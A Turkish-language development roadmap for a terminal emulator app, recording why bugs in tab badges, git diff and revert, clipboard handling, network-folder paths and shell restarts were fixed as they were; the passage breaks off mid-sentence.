# Geliştirme notları

Bu dosya bir değişiklik günlüğü değil, **yol haritası**: neyin neden öyle
yapıldığını ve neyin hâlâ açık olduğunu tutuyor. Amaç, aylar sonra "şunu da
ekleyelim" dendiğinde aynı kararları baştan tartışmak zorunda kalmamak.

`README.md` ürünü TANITIYOR; ne yaptığı ve nasıl kullanıldığı
[`docs/ozellikler.md`](docs/ozellikler.md)'de, derleme, testler ve yayın
[`docs/gelistirme.md`](docs/gelistirme.md)'de. Burası ise geliştirmenin
arkasındaki gerekçeleri ve açık işleri tutuyor. Bir karar kalıcılaştıysa yeri o
belgeler, hâlâ tartışmaya açıksa burası.

Ayrıntılı gerekçeler kodun kendisinde: aşağıdaki her madde ilgili dosyayı
işaret ediyor ve o dosyadaki yorum "neden" sorusunu tam olarak yanıtlıyor.
Burada yalnızca özet ve bağlantı var.

---

## 1. Yapılanlar

### 1.1 Sekme rozeti ve profil bağı

| Ne | Nerede |
|---|---|
| Kabuk rozeti (`PS`, `CMD`, `WSL`) açılıp kapanabilir ayar | `Appearance.showShellBadge`, Ayarlar › Görünüm › Sekmeler |
| Rozet `?` gösteriyordu — düzeltildi | [`lib/labels.ts`](src/lib/labels.ts) `resolveProfile`, [`lib/tabs.ts`](src/lib/tabs.ts) `healTabProfiles` |
| Rozet okunmuyordu (koyu profil rengi) | [`lib/themes.ts`](src/lib/themes.ts) `readableAccent` |

**`?` neden çıkıyordu.** Sekme kabuğunu bir profil KİMLİĞİ ile tutuyor. Profil
silindiğinde ya da "Ayarları sıfırla" profilleri yeniden ürettiğinde kimlik
boşa düşüyor. Rust tarafı açarken varsayılana düşüyor (`store::resolve_profile`),
yani sekme çalışmaya devam ediyordu; arayüz ise TAM eşleşme arayıp `?`
yazıyordu. İki taraf artık aynı düşüş sırasını kullanıyor ve bağ kalıcı olarak
onarılıyor (açılışta, profil silmede, ayar sıfırlamada).

**Rozet neden görünmüyordu.** Windows PowerShell profilinin rengi `#0e4d92`
(koyu lacivert) ve koyu tema yüzeyinde karşıtlığı 1.4:1 — 9px kalın bir metin
için tümüyle okunmaz. Tema renkleri zaten `ensureContrast`ten geçiyordu;
atlanan yer KULLANICININ SEÇTİĞİ renklerdi. `readableAccent` tonu koruyup
yalnızca gerektiği kadar itiyor, yani "PowerShell mavisi" mavi kalıyor.

Testler: `lib/labels.test.ts`, `lib/theme.test.ts`, `components/shellBadge.test.tsx`.

### 1.2 Görünüm düğmeleri ve düzen

- Dosya ağacının açma/kapama düğmesi başlık çubuğunun sol köşesinde
  ([`App.tsx`](src/App.tsx), sınıf `.view-btn`). Kenar çubuğununki de oradaydı;
  "ilgili sayfa başlığının yanında olsun" isteğiyle taşındı
  ([`SidebarToggle`](src/components/SidebarToggle.tsx)). Her durumda TEK yerde
  ulaşılmalı: sütun panelleri `ColumnPanel`den alıyor, yoksa panel açıkken çubuk
  gizlenemezdi. Klasik ve Premium'da tam sayfa sekme çubuğunu örtüyor ama çubuğu
  örtmüyor; gizli çubuğun düğmesi o zaman sayfanın başlığında (`kokpit.test.tsx`,
  `pageLayer.test.tsx` › "kenar çubuğu düğmesi").
- Kenar çubuğunun daraltma durumu ayarda (`Appearance.sidebarCollapsed`) —
  kapatan kullanıcı uygulamayı yeniden açtığında da kapalı bekliyor.
- Sekme satırında başlık ile yol arasına nefes payı (`.tab-row-body` gap).
- Kaydırma çubuğu 14px → **9px**. Tek yolu xterm'in `overviewRuler.width`
  seçeneği; xterm içeride `verticalScrollbarSize = overviewRuler?.width || 14`
  diyor. Yan etkisi bilinçli: arama eklentisi `matchOverviewRuler` rengini
  zaten veriyordu ama sütun kapalı olduğu için o renk ÖLÜYDÜ — artık
  eşleşmeler çubuğun yanında işaretleniyor.
- Sütun açılınca xterm sol kenarına koşulsuz 1px çizgi atıyor
  (`_renderRulerOutline`); rengi terminal zeminine eşitlenerek görünmez
  yapıldı ([`lib/themes.ts`](src/lib/themes.ts)).
- `.xterm` sağ dolgusu 14px → 4px: çubuk dolgunun içinde kaldığı için sağda
  ölü bir şerit bırakıyordu.
- "En alta in" düğmesi (geriye kaydırıldığında görünüyor) ve süre rozeti,
  çubukla çakışmayacak biçimde konumlandı. **Bu üç sayı birbirine bağlı**
  (çubuk genişliği, sağ dolgu, düğme/rozet konumu) ve üçü ayrı dosyada — ilişki
  `styles/layout.test.ts` içinde testle bağlı.

### 1.3 Terminal davranışı

- **"Önceki oturum burada bitti" ayıracı artık DOM'da çiziliyor.** Terminale
  metin olarak yazılan bir satır yazıldığı genişliğe donuyor: çekmece açılınca
  taşıyor, pencere genişleyince sola yapışık kalıyordu. Terminale yalnızca boş
  bir satır açılıp işaretleniyor; yazıyı ve çizgileri katman çiziyor
  ([`TerminalSession.start`](src/terminal/TerminalSession.ts),
  [`TerminalBlocks`](src/components/TerminalBlocks.tsx), `.restore-divider`).
- **Sunucu şeridi** (`SUNUCU`) üç ayrı hatadan geçti:
  1. Her istek günlüğü yeni bir adres sayılıyordu → köken (`origin`) bazında
     teklileştirme.
  2. Adres yakalayan regex `[` ve `]`'yi dışlıyordu → `http://[::]:1452` hiç
     eşleşmiyordu. Ana makine konumunda parantezlere izin verildi.
  3. Sarılan satırlarda adres ikiye bölünüyor ve `http://localhost` gibi yarım
     bir parça rozete dönüşüyordu → sarılan satırlar araya satır sonu konmadan
     birleştiriliyor ([`lib/serverScan.ts`](src/lib/serverScan.ts) `isWrapped`).

  Joker adresler (`[::]`, `0.0.0.0`) `localhost` olarak gösteriliyor: tarayıcıya
  yazılabilecek adres o.
- **`cd` yazarken dizin önerisi** ([`lib/cdSuggest.ts`](src/lib/cdSuggest.ts)).
  Geçmiş çoğu komut için doğru kaynak ama `cd` için değil — cevabı diskte.
  Ara yollara iniyor (`cd src/comp`), boşluklu klasörü alıntılıyor, ön ekle
  başlayanları öne alıyor. Mutlak yol yazılırsa geçmişe bırakıyor.
- **Öneri listesinde seçili satır görünür kalıyor** (`scrollIntoView`,
  `block: "nearest"`). Öncesinde ok tuşlarıyla seçim listenin dışına çıkıyordu.
- "Kabuk kapandı" kutusu: metin üstte, düğmeler altta.

### 1.4 Git değişiklikleri paneli

- Durum artık **simge**: kalem/artı/eksi/ok/kesik çember. Metin `title` ve
  `aria-label` içinde. Eski metin sütunu 88px sabit yer tutuyordu ve o yer
  dosya YOLUNDAN çıkıyordu.
- **Takip edilmeyen dosya sarı** (`--warn`), eklenen yeşil: ikisi de yeşilken
  "yeni dosya eklendi" diye okunuyordu. Simgesinde artı YOK — artı "eklendi"
  demek. İpucu da açık: "Takip edilmiyor — henüz git add yapılmamış".
- **Satır eylemleri**: yolu kopyala, değişiklikleri geri al, dosyayı aç.
  Satırın üstündeyken görünüyorlar; katlama düğmesinin DIŞINDA (iç içe düğme
  hem geçersiz işaretleme hem karışık tıklama).
- **Geri alma iki ayrı iş** ([`src-tauri/src/git.rs`](src-tauri/src/git.rs)
  `revert`): takip edilen dosya HEAD'e döner (önce indeks çözülür, sonra
  çalışma ağacı yazılır — dosya HEAD'de yoksa ikinci adım başarısız olur ve bu
  DOĞRUDUR, dosya takipsiz hâle döner, silinmez); takipsiz dosya SİLİNİR ve bu
  geri alınamaz. Onay metni ikisini ayırıyor. Yıkıcı olduğu için davranışı
  GERÇEK bir depo üzerinde test ediliyor (`git_tests.rs`, `geri_alma_*`);
  özellikle "indekste olup HEAD'de olmayan dosya SİLİNMEZ" durumu.
- **Diff'te satır numarası**: fark metninde numara yok, hunk başlığından
  sayılıyor. Bağlam satırı iki sayacı da ilerletir, ekleme yalnızca yeniyi,
  silme yalnızca eskiyi ([`lib/diff.ts`](src/lib/diff.ts)).

### 1.5 Favoriler

- **Gruplar (klasörler)**. Klasör ayrı bir varlık DEĞİL, favorinin üzerinde
  duran serbest bir metin; liste ondan türetiliyor. Böylece "klasör oluştur /
  sil / boş klasör" diye üç ayrı durum doğmuyor: ad yazmak klasörü var ediyor,
  son favori taşınınca kendiliğinden kayboluyor.
- **Sıra tek kaynaktan**: favoriler dizisinin kendisi. Klasörleme onun üzerine
  bir görünüm; klasör başına ayrı sıra tutmak aynı bilgiyi iki yerde tutmak
  olurdu ([`lib/favoriteGroups.ts`](src/lib/favoriteGroups.ts)).
- **Sürükle-bırak**: satıra bırakmak "bunun önüne", başlığa bırakmak "bu
  klasörün sonuna". Taşıma sırayı ve klasörü TEK işlemde değiştiriyor.
- **Daraltma** kalıcı (`Appearance.collapsedFavoriteFolders`), arama sırasında
  yok sayılıyor. "Hepsini aç/kapat" düğmesi tüm gruplara bakıyor, yalnızca
  görünenlere değil.
- **Kopyalama kısayolu seçili favorinin** (0.4.31'den sonra). BİLDİRİLEN (macOS):
  "favoriler sekmesinde birden fazla kez kopyalama yapınca her zaman ilk kopyalamayı
  veriyor." Kısayol yalnızca terminaldeki seçimi tanıyordu: tıklanan favori yerine orada
  daha önce seçilmiş metin yeniden kopyalanıyordu (eski kodla görüldü). Panel artık
  seçili satırını bildiriyor (`lib/clipboard.ts`, `provideRowCopy`), `App.tsx` önce ona
  soruyor. Başka yere tıklamak ya da başka bir tuş seçimi bırakıyor; bırakmasaydı
  mac'te ⌘C çalışan komutu durduramazdı.
- **Kopyalama Rust'tan** (`clipboard_write_text`). WebKit `navigator.clipboard`a yalnızca
  kullanıcı eyleminin içinde izin veriyor, hatası da yutuluyordu; şimdi sonuç
  bildiriliyor. Mac'te yalnızca CI'daki pano testi koşuyor, uygulamada denenmedi.

### 1.6 Ayarlar ve aktarım

- Ayarlar › Hakkında altında **geliştirici bilgileri**: ad, kaynak deposu
  (tarayıcıda açan düğme), lisans, telif.
- İçe aktarma seçenekleri yeniden adlandırıldı: **Üzerine yaz / Üzerine ekle /
  Atla**. "Değiştir" neyin neyle değiştiğini söylemiyordu. "Üzerine yaz"
  seçilince NE SİLİNECEĞİ de yazıyor.

### 1.7 Veri bütünlüğü (sessiz hatalar)

Bunlar kullanıcıya "arayüz hatası" gibi görünen ama aslında veriyi bozan
sorunlardı:

- **Yinelenen sekme kimliği.** Birleştirmeli içe alma çakışan GRUP kimliğini
  yeniliyor ama içindeki SEKME kimliklerini yenilemiyordu. Aynı kimlik iki
  grupta olunca arayüz ilk eşleşmede duruyor: tıklanan sekme yerine öteki
  seçiliyor, kapatma yanlış sekmeyi kapatıyor, iki sekme tek oturumu
  paylaşıyor. Hem kaynak düzeltildi
  ([`transfer.rs`](src-tauri/src/transfer.rs) `ensure_unique_tab_ids`) hem
  diskte duran bozuk dosya açılışta onarılıyor
  ([`store.rs`](src-tauri/src/store.rs) `load_workspace`).
- **Ağ klasöründeki PowerShell sekmesi ev klasöründe açılıyordu.** Betik klasörü
  iki işaretle bildiriyor. `633;P;Cwd` doğruydu, OSC 7'de ise yolun başına fazladan
  bir bölü konuyordu: arayüz ondan `///sunucu/pay` okuyup doğrunun üstüne yazıyor,
  Windows da bu yolu klasör saymıyordu. Kilitli sekmede klasör her istemde
  "değişti" sanılıyor ve kabuk durmadan geri çağrılıyordu (ölçüldü: tek komuttan
  sonra 5 saniyede 98 istem). [`nterminal.ps1`](src-tauri/shell-integration/nterminal.ps1)
  artık `file:////sunucu/pay` yazıyor, [`lib/osc.ts`](src/lib/osc.ts) onu
  `\\sunucu\pay` diye okuyor, eski kayıtları `load_workspace` düzeltiyor. Standart
  yazım (`file://sunucu/pay`) seçilmedi: macOS, WSL ve Git Bash aynı yere makinenin
  kendi adını koyuyor, ikisi ayırt edilemiyor. macOS'taki PowerShell 7'de de
  `//Users/ali` çıkıyordu, aynı değişiklik onu da kapatıyor (betik burada o yolla
  çağrılarak görüldü, Mac'te denenmedi).
- **Kapalı ağ sunucusu pencereyi donduruyordu.** Windows yanıt vermeyen sunucudaki bir
  klasörü 42 saniye arıyor; `pty_spawn` bunu ana iş parçacığında soruyor. PowerShell'de
  yukarıdaki hata bunu gizliyordu (yanlış yola "yok" yanıtı hemen geliyor), Git Bash'te
  zaten vardı. Oturum ağ klasörünü kabuktan önce arka planda soruyor (`dir_exists`),
  sekme o sırada "Kabuk başlatılıyor…" diyor. Klasöre bakan komutlar (`list_dirs`,
  `reveal_in_explorer`, beş saniyede bir koşan `git_fingerprint`) da `async` oldu.
  Ölçüldü: ana iş parçacığının en uzun yanıtı 42 saniyeden 0,15 saniyeye indi.
  `pty_spawn` eş zamanlı kaldı: arka plana alınsa kabuk doğarken gelen boyut değişikliği
  ve kapatma boşa düşerdi. Kapsam dışı: bağlı ağ sürücüsü (`Z:`) ve profilin kendi
  klasörü hâlâ orada soruluyor. Sunucu kapalıyken açılan sekme ev klasörüne düşüyor ve
  kayda da o geçiyor, kilitli sekmede bile; eski davranış, değişmedi.
  Session taraması da aynı soruda takılıyordu: her sekmenin klasörüne bakıyor, kapalı tek
  sunucu 32 ms'lik listeyi 42 saniye geciktiriyordu. [`agents.rs`](src-tauri/src/agents.rs)
  `share_open` paylaşımı ayrı bir iş parçacığında soruyor; 3 saniyede yanıt gelmezse
  klasörleri diske bakmadan yazılıyor, geç gelen yanıtı sonraki tarama görüyor.
  Portlar'ın proje taraması (`projects::scan`) da aynı denetimden geçiyor, kapalı
  sunucudaki klasörü atlıyor: üç kapalı sunuculu düzende liste 45 saniye boş kalıyordu,
  3 saniyede geliyor.
- **Boş çalışma alanı yazımı.** Açılış tamamlanmadan `persistNow` çağrılırsa
  diskteki dokuz sekmelik düzen boş bir dosyayla değişiyordu (bir kez oldu;
  Rust'ın `snapshot_if_shrinking` yedeği kurtardı). Artık açılış bitmeden ve
  açılış düştüğünde yazma yapılmıyor.
- **PowerShell işaretlerinde Türkçe harf bozuluyordu.** Betik işaretleri
  `[Console]::Write` ile yazıyordu; o, metni konsolun kod sayfasına (İngilizce
  Windows'ta 437) çeviriyor ve `ğ ş ı İ` yerine `g s i I` koyuyor. Uygulama
  `Mağaza` yerine var olmayan `Magaza` klasörünü öğreniyordu: yeniden açılan
  sekme ev klasörüne düşüyor, oradan açılan yeni sekme aynı klasörde
  başlamıyor, geçmişe de bozuk komut yazılıyordu. İstem doğru göründüğü için
  ekrandan anlaşılmıyordu. Artık `$Host.UI.Write`, istemin kendi yolu
  ([`nterminal.ps1`](src-tauri/shell-integration/nterminal.ps1) `__NTermOsc`).
  Elenenler: `[Console]::OutputEncoding`i UTF-8 yapmak kullanıcının
  programlarını da değiştirirdi; harfleri kaçışlamak OSC 7'yi düzeltmiyor.
  Eski sürümün bozuk kaydettiği klasör ve komutlar onarılmıyor: o sekme
  güncellemeden sonra bir kez daha ev klasöründe açılır.
- **Git Bash'te Türkçe harf `MaM-DM-aza` gibi görünüyordu.** Betiği yükletmek
  için `--login` çıkarılıyor, Git'in dil ayarını yapan `lang.sh`yi ise o
  okutuyor. [`nterminal.sh`](src-tauri/shell-integration/nterminal.sh) dil hiç
  verilmemişse `LANG=C.UTF-8` veriyor; kullanıcının seçtiği dil kalıyor, WSL ve
  macOS'a dokunulmuyor. Windows'un dili (`tr_TR.UTF-8`) seçilmedi: onunla
  `printf "%.2f" 1.5` hata veriyor, `INSTALL` küçük harfe `ınstall` diye
  dönüyor (ölçüldü).
- **İçe aktarmadan sonra "etkin terminal yok".** `reloadWorkspace` oturumları
  kapatıp epoch'ları SIFIRLIYORDU; React barındırıcıyı `tabId:epoch`
  anahtarıyla tanıdığı için hiç yeniden başlatılmamış bir sekmede anahtar
  değişmiyor ve oturum yaratan etki bir daha koşmuyordu. Sıfırlama yerine
  artırma.
- **Ekran çıktısı duruyor, sekme boş açılıyor.** `flushAllState` çıktısı
  değişmemiş sekmeyi yeniden yazmıyor ve `hasScrollback` işaretini depodan
  taşıyordu; işaret ise yalnızca diske giden kopyada `true` oluyordu. Araya
  yeni çıktı girmeden yapılan ikinci kayıt (iki dakikalık güvenlik kaydı,
  sonra kapanış) `false` yazıyordu. O açılışta hiç bakılmamış sekme de aynı
  sonuca düşüyordu. Artık işaretin tek yeri depo: kayıt onu orada düzeltiyor,
  `workspace.json` oradan yazılıyor. 0.4.32'ye kadar düşürülmüş işaretleri
  `load_workspace` onarıyor: `.ansi` dosyası duruyorsa işaret geri konuyor.
  Kuralın bedeli: **gösterilmemesi gereken ekran diskte kalmamalı.** "Terminali
  temizle" bu yüzden kaydedilecek değişiklik sayılıyor, boş ekranla yeniden
  başlatma dosyayı siliyor, açılıştaki temizlik de işareti olmayan dosyayı
  atıyor (geri yükleme kapalıyken eskimiş ekran, ayar açılınca geri gelirdi).
- **Git Bash sekmesi ev klasöründe açılıyordu.** Orada `$PWD`
  `/c/Users/x` biçiminde ve sekmenin klasörü öyle kaydediliyordu; `pty.rs` onu
  "klasör yok" sayıyor, Sessions bölümü de projesine bağlayamıyordu.
  [`nterminal.sh`](src-tauri/shell-integration/nterminal.sh) artık Windows
  yolunu bildiriyor, eski kayıtları `load_workspace` çeviriyor. Sürücü yolu
  metinle çevriliyor, `pwd -W` ile değil: o, bağlantılı klasörün (junction)
  adını değil hedefini veriyor. `pwd -W` yalnızca kabuğun kendi bağladığı
  klasörlerde (`/tmp`, `/usr`) soruluyor. WSL, macOS ve Linux'ta `-W` yok,
  `$PWD` olduğu gibi gidiyor. **WSL sekmesi hâlâ ev klasöründe açılıyor**:
  `/home/x` Windows'ta bir klasör değil, bu düzeltme ona dokunmuyor.

### 1.8 Geliştirme ortamı

**`win-env.ps1` artık `Platform` değişkenini içeri almıyor.** `vcvars64.bat`
ortama `Platform=x64` yazıyor; MSBuild ortam değişkenlerini özellik olarak
okuduğu için çıktı klasörü `bin/Debug/<tfm>` yerine `bin/x64/Debug/<tfm>`
oluyordu. Zincir tek yönlü: betik ortamı oturuma alıyor → `dev.ps1` `tauri dev`
çağırıyor → cargo `nterminal.exe`i başlatıyor → **uygulama açtığı her kabuğa
kendi ortamını veriyor**. Yani bir terminal, kullanıcının derleme çıktısının
YERİNİ değiştiriyordu ve belirti uygulamada değil kullanıcının projesinde
çıkıyordu (`ijwhost.dll` bulunamıyor). Kural `lib/devEnv.test.ts` ile bağlı.

### 1.9 Durum çubuğu, arayüz ölçüsü ve terminalin korunması

**Yeni grup açmak ilk grubun terminalini boşaltıyordu.** Bildirilen belirti:
ilk grupta `ng serve` çalışırken yeni grup açılınca o sekmenin ekranı
siliniyor. Zincir iki halkalı ve ikisi de ayrı ayrı düzeltildi:

1. Yeni grubun bir çizim boyunca sekmesi yok (sekmeyi `App` bir etkide
   ekliyor). [`TerminalArea`](src/components/TerminalArea.tsx) o çizimde "hiç
   sekme yok" kutusunu ALANIN YERİNE döndürüyordu — yani yalnızca yeni grubun
   değil, bağlı HER sekmenin barındırıcısı ağaçtan çıkıyordu. Kutu artık alanın
   İÇİNDE bir katman.
2. React barındırıcıları yeniden kurunca `attach` ikinci kez çağrılıyor ve
   orada `term.open()` vardı — **xterm ikinci çağrıda hiçbir şey yapmıyor**
   (`if (this.element?.ownerDocument.defaultView && this._coreBrowserService) return`).
   Terminalin düğümü kopmuş eski kabın içinde kalıyor, yeni kap boş duruyordu.
   [`TerminalSession.attach`](src/terminal/TerminalSession.ts) artık düğümü
   TAŞIYOR.

Testler: `components/emptyGroup.test.tsx` (düğüm kimliği korunuyor mu),
`terminal/reattach.test.ts` (ikinci kap, yeniden açma değil taşıma).

**Durum çubuğu artık yalnızca kimlik taşıyor.** Grup, profil, klasör görünür;
okumalar (komut çalışıyor, komut takibi, geçmişten tamamlama, pid, komut ve
sekme sayısı) "⋯" menüsünde. Eski ayrım YER darlığına göreydi — hepsi çubuktaydı,
sığmayan menüye düşüyordu; sonuç pencere genişliğine göre değişen bir şeritti.
Rozetlerin ipuçları da kayboldu sanılmasın diye `MenuEntry`nin `info` girdisine
`title` eklendi. Sığdırma hesabı duruyor (`lib/statusFit.ts`) ama gerekçesi
değişti: çubukta kalan üç öğenin ikisini KULLANICI adlandırıyor. "⋯" artık her
düzeyde hesaba giriyor, çünkü kalıcı.

**"Kabuk önerisi" → "Geçmişten tamamlama".** Eski ad ne dediğini söylemiyordu:
neyin önerildiği de, kimin önerdiği de belirsizdi. Yapılan iş şu — kabuk,
geçmişte çalıştırılan komutlardan satırın kalanını tamamlıyor.

**Arayüz yazı tipi ayrı bir ayar** (`Appearance.uiFontFamily`, `uiFontSize`).
`styles/global.css` içindeki 98 `font-size` değeri `rem`e çevrildi ve kök
`--ui-font-size`e bağlandı; `em` değil `rem` çünkü `em` iç içe kurallarda
KATLANIYOR. Terminal etkilenmiyor: xterm ölçüsünü JS seçeneğinden alıyor ve
kendi ölçüm elemanlarına açıkça yazıyor (`.xterm-rows`, genişlik önbelleği).
Metin taşıyan iki sabit yükseklik (`.tab`, `.group-row`) asgariye çevrildi.

### 1.10 Gruplanmamış sekmeler, Ctrl+C ve geçmiş paneli

**Sekme artık bir gruba ait olmak zorunda değil.** Bildirilen istek: "Bir
sekmeyi illa gruba eklemeye gerek olmamalı… her zaman bir grup seçili olduğu
için sağ tıklayıp sekme ekle dediğimde seçili gruba ekleniyor." MODEL
DEĞİŞMEDİ — sekmeler yine bir grubun içinde. Değiştirmek "sekme nerede
yaşıyor" sorusunu geçmiş kaydından favori süzgecine, bölme kipinden aktarıma
kadar her yerde ikiye bölerdi. Bunun yerine TEK bir grup `ungrouped` olarak
işaretleniyor ve kenar çubuğunda **başlıksız düz bir liste** olarak, en üstte
çiziliyor. Kova talep üzerine kuruluyor (`addLooseTab`), son sekmesi kapanınca
kayboluyor, süzgeçten muaf ve en üstte sabit. Adı çeviriden geliyor
(`groupLabel`), çünkü kullanıcının koyduğu bir ad değil.
Kokpit ayrı: sütun yalnızca etkin grubu gösteriyor, boşluk o grubun içi. BİLDİRİLEN:
"sağ tıkla yeni sekme diyip tıklarsam farklı bir grupta yeni sekme açıyor." Orada *Yeni
sekme* etkin gruba açılıyor, gruplanmamış sekme menünün kendi satırı.
Testler: `store/looseTab.test.ts`, `lib/tabs.test.ts`, `components/groupRail.test.tsx`.

**"Gösterilecek fark yok" — iki git kuralının ayrışması.** `status --porcelain`
yolları her zaman depo KÖKÜNE göre veriyor; `diff -- <yol>` ise pathspec'i
BULUNULAN DİZİNE göre çözüyor. Kabuk bir alt klasördeyken ikisi tutmuyor ve
çıktı boş dönüyordu. Aynı sebeple `revert` de sessizce hiçbir şey yapmıyordu —
yıkıcı bir işlemin sessizce çalışmaması daha kötü, kullanıcı geri alındığını
sanıyor. Komutlar artık KÖKTEN koşuyor ([`git.rs`](src-tauri/src/git.rs)
`work_dir`) ve `GitInfo.root` arayüze taşınıyor ("dosyayı aç" tam yolu ondan
kuruyor). Testler: `git_tests.rs` `alt_klasorden_*`, `GitChanges.test.tsx`.

**Ctrl+C ile durdurma — iki basış.** Komut çalışırken kutu kapanıp yerine şerit
geliyor, odak terminalin DIŞINDA kalıyor ve genel kopyalama dalı tuşu
yutuyordu; kabuğa SIGINT hiç gitmiyordu. İki basış kullanıcının isteği: aynı
tuş kopyalama da demek. İlk basış silahlıyor (şerit kırmızıya dönüp "tekrar
basın" yazıyor, şerit yoksa balon), ikincisi durduruyor; silah 1.5 sn sonra
kendiliğinden düşüyor. **Terminalin içi hariç** — orada düz Ctrl+C kabuğun
kendi tuşu ve tek basışta gitmeli. Testler: `store/stopRunning.test.ts`.

**Komut kutusuna yapıştırma.** mac'te Cmd+V burada yakalanıp `session.paste()`e
gidiyordu; o da `navigator.clipboard.readText()` çağırıyor ve WebKit panoyu
okumak için kendi "Paste" düğmesini çiziyor. İzin verilse bile metin KUTUYA
değil kabuğa giderdi. Kutu zaten bir `textarea`: kopyala/yapıştır artık
yakalanmıyor. Aynı satırın ikizi kaçış kapısındaydı (`e.ctrlKey || e.metaKey`)
ve mac'te Cmd+C'yi SIGINT'e çeviriyordu — yalnızca gerçek Ctrl'e bağlandı.

**Yapıştırma, ikinci tur: "Paste" düğmesi hiçbir yoldan çıkmıyor.** Düğme
kutunun DIŞINDAN geri geldi: terminalin sağ tık menüsündeki "Yapıştır", sağ
tıkla yapıştırma ayarı ve odak kutuda değilken basılan kısayol hâlâ
`navigator.clipboard.readText()` çağırıyordu. Pano artık Rust tarafından
okunuyor ([`platform.rs`](src-tauri/src/platform.rs) `clipboard_text`,
`arboard` yalnızca metin), WebKit'e hiç sorulmuyor. "Tıklıyorum, bir şey
olmuyor" kısmı da buradaydı: metin `term.paste()`e gidiyordu ve kutu açıkken
terminalin girdisi kapalı (`disableStdin`), xterm onu sessizce atıyordu. Karar
tek yerde, [`useStore.ts`](src/store/useStore.ts) `pasteClipboard`: kutu
açıksa imlecin olduğu yere, değilse terminale. Testler:
`store/pasteClipboard.test.ts` (kaynakta `clipboard.readText` kalmadığını da
bağlıyor), `components/terminalPaste.test.tsx`, `CommandInput.test.tsx`.

**Diff'te bağlam açıcıları** (eski açık iş 2.2). Fark bloklarının arasındaki
değişmemiş satırlar artık açılabiliyor: "59 değişmemiş satır" yazan bir şerit,
solunda satır numarası sütunuyla aynı genişlikte bir düğme bloğu, iki ok ve
elli satırlık adımlar.

Tasarımın iki kararı var. Birincisi satırların NEREDEN geldiği: ilk taslak
`git diff -U<n>` ile daha geniş bağlam istemeyi öneriyordu ama `-U` her hunk'ın
İKİ yanını birden açıyor, yani "yukarıyı aç" diye bir şey yok. Onun yerine
dosyanın kendisi okunuyor (`readTextFile`) — çalışma ağacındaki dosya farkın
YENİ tarafı, açılan satırlar doğrudan oradan. İkincisi adlandırma: açılma
miktarları EKRANDAKİ yöne göre tutuluyor (`top` / `bottom`), kaynağa göre değil
("önceki hunk'tan aşağı") — kaynağa göre adlandırma okla ters düşüyordu.

Metin "gizli" DEMİYOR: satırlar saklanmıyor, yalnızca değişmedikleri için
gösterilmiyorlar — "gizli" bir sır ima edip okuyanı "neden" diye
düşündürüyordu. Düzen de iki parçalı (Warp'ın açıcısı gibi): solda düğme
bloğu, sağda okunacak metin. Önce hepsi tek bir sıraydı ve düğmeler şerit
zemininde yüzüyordu; nereye basılacağı ancak imleç üzerine gelince belli
oluyordu.

**Kabuk kapanınca otomatik yeniden başlatma.** "Bu sekmedeki kabuk kapandı"
kutusu kalktı; kabuk düşünce sekme kendiliğinden yeni bir kabuk açıyor. Asıl iş
iki koruma:

- **Döngü.** Koşulsuz yeniden başlatma, açılamayan bir kabukta saniyede
  yüzlerce süreç demek. Kural "arka arkaya HEMEN ölme" (`AUTO_RESTART_GAP_MS`):
  kabuk bu süreden kısa yaşadıysa ikinci kez denenmiyor ve karar kullanıcıya
  bırakılıyor — kutu yalnızca o durumda çıkıyor, metni de tekrarı anlatıyor.
- **Ekran.** Yeniden başlatma xterm örneğini yeniden kuruyor ve yeni örnek boş
  açılıyor; elle basılan bir düğmede göze alınabilir bir bedeldi, kendiliğinden
  olunca değil. `restartTab` artık ekranı serileştirip kaydırma tamponuna
  yazıyor — oturum geri yüklemenin zaten kullandığı yol, dolayısıyla ayıraç da
  kendiliğinden doğru yerde çiziliyor.

Testler: `store/autoRestart.test.ts` (döngü koruması dâhil; sahte saat testler
arasında bir saat ileri alınıyor, çünkü kayıt modül düzeyinde yaşıyor).

**Satır düzeni.** Sayaç (`+15 -1`) dosya adının yanına alındı; sağ uç eylemlere
bırakıldı ve eylemler artık HER ZAMAN görünür (soluk, satır üstündeyken tam).
Eylemler mutlak konumdan AKIŞA geçti: mutlak konum sayaçla çakışmayı garanti
ediyordu, akışta çakışma diye bir şey kalmıyor ve yola ayrılan yer kendiliğinden
doğru hesaplanıyor. Yol da artık esnemiyor yalnızca sıkışıyor (`flex: 0 1 auto`),
yoksa bütün boşluğu yiyip sayacı sağ uca itiyordu.

**İki yarış ve bir gürültü** aynı özellikte peş peşe çıktı, üçü de burada:

1. *"Dosya okunamadı" diyor ama dosya var.* Fark ile dosya tek bir etkide arka
   arkaya isteniyordu ve `lines` etkinin BAĞIMLILIĞIYDI: `setLines` bir yeniden
   çizim tetikliyor → React etkiyi yeniden koşmadan önce eskisinin temizliğini
   çağırıyor → temizlik `cancelled = true` diyor → yoldaki dosya okuması
   atılıyordu. Belirti yalnızca GERÇEK IPC gecikmesinde görünüyordu; sahte IPC
   anında çözüldüğü için testler yakalamıyordu. Bugün "bunu zaten getirdim mi"
   sorusunu bir ref anahtarı yanıtlıyor, durum bağımlılık değil. Test okumayı
   bilinçli olarak bir sonraki döngüye atıyor — hatayı ancak öyle üretiyor.
2. *Panel yeniden boyutlandırmada bozuluyordu* — ayrıntısı §1.10'da.
3. *Künye satırları* (`diff --git`, `index`, `--- a/`, `+++ b/`) artık
   çizilmiyor: dosya adı satırın başlığında zaten yazıyor ve bu dört satır dar
   panelde görünen farkın üçte birini yiyordu. Ayrım "meta mı" değil "başka
   yerde yazıyor mu": `Binary files`, `rename from/to`, `similarity index` ve
   `old/new mode` KALIYOR — tek kaynakları o satırlar.

Hunk başlığı (`@@ -10,7 +10,8 @@`) artık çizilmiyor: söylediği iki şeyden biri
şeridin kendisinde (kaç satır), öteki numara sütununda. Başlığın tek özgün
parçası olan kapsayan işlev adı şeridin sağına taşındı. Dosya okunamıyorsa
(silinmiş, ikili) şerit yine yazıyor ama düğmesiz — kopukluk gerçek, yalnızca
açılamıyor. Testler: `lib/diff.test.ts`, `components/GitChanges.test.tsx`.

**Boş satırda yukarı ok: geçmiş paneli.** Warp'ın davranışı istendi — kutunun
ÜSTÜNDE "GEÇMİŞ" başlıklı panel. Panel zaten vardı (`SuggestionBar`), eksik
olan onu boş satırda açan yoldu (`recentCommands` + `openHistorySuggestions`).
Önceki hâli Ctrl+R penceresini açıyordu; doğru işi yapıyordu ama ekranın
ortasında bir örtü olarak. Panel açıkken Enter seçileni KUTUYA yazıyor,
çalıştırmıyor: tek Enter'la geçmişten komut koşturmak `rm -rf` sınıfı bir kaza.

**Liste O SEKMEYE ait.** İlk hâli tüm sekmelerin ortak havuzundan geliyordu ve
